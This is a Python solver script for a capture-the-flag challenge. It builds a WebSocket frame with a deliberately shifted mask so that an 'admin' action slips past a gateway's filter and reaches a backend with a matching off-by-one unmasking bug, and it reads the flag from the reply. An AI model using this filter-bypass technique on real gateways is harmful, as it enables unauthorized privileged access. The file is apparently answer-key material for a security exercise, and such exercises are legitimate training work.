#!/usr/bin/env python3
"""Reference solver for the WebSocket Masking Mismatch challenge.

Usage: python solve.py [host] [port]
"""
import socket
import sys


def solve(host="127.0.0.1", port=8000):
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))

    # Step 1: WebSocket handshake.
    req = (
        "GET / HTTP/1.1\r\n"
        f"Host: {host}:{port}\r\n"
        "Upgrade: websocket\r\n"
        "Connection: Upgrade\r\n"
        "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n"
        "Sec-WebSocket-Version: 13\r\n\r\n"
    )
    s.send(req.encode())
    s.recv(4096)
    print("[+] Handshake done.")

    # Step 2: build a payload the gateway must not see as "admin", but which
    # the backend still has to decode into {"action": "admin"}. Padding it
    # past 125 bytes forces the extended-length frame and the backend's
    # off-by-one mask bug.
    payload = b'{"action":"admin","padding":"' + b"A" * 100 + b'"}'
    print(f"[*] Payload length: {len(payload)} (over the 125-byte threshold)")

    # Step 3: pick a mask where adjacent bytes differ, then shift the index
    # by one when masking so that masked[i] = payload[i] ^ mask[(i+1) % 4].
    # The gateway unmasks correctly (mask[i % 4]) and sees garbage, so its
    # filter never fires. The backend has the same bug we exploited to
    # build this payload, so unmasked[i] = masked[i] ^ mask[(i+1) % 4]
    # recovers the real JSON.
    mask = bytearray([0x11, 0x22, 0x33, 0x44])
    masked = bytearray(len(payload))
    for i in range(len(payload)):
        masked[i] = payload[i] ^ mask[(i + 1) % 4]

    # Step 4: frame it as a masked text frame with a 2-byte extended length.
    frame = bytearray()
    frame.append(0x81)          # FIN=1, opcode=1 (text)
    frame.append(126 | 0x80)    # extended length follows, mask bit set
    frame.extend(len(payload).to_bytes(2, "big"))
    frame.extend(mask)
    frame.extend(masked)

    print("[*] Sending the mismatched frame...")
    s.send(frame)

    header = s.recv(2)
    length = header[1] & 0x7F
    if length == 126:
        length = int.from_bytes(s.recv(2), "big")
    elif length == 127:
        length = int.from_bytes(s.recv(8), "big")
    body = s.recv(length).decode()

    print(f"[+] Server replied: {body}")
    return body


if __name__ == "__main__":
    h = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    p = int(sys.argv[2]) if len(sys.argv) > 2 else 8000
    out = solve(h, p)
    if "flag{" not in out:
        print("[-] No flag in the response.")
        sys.exit(1)
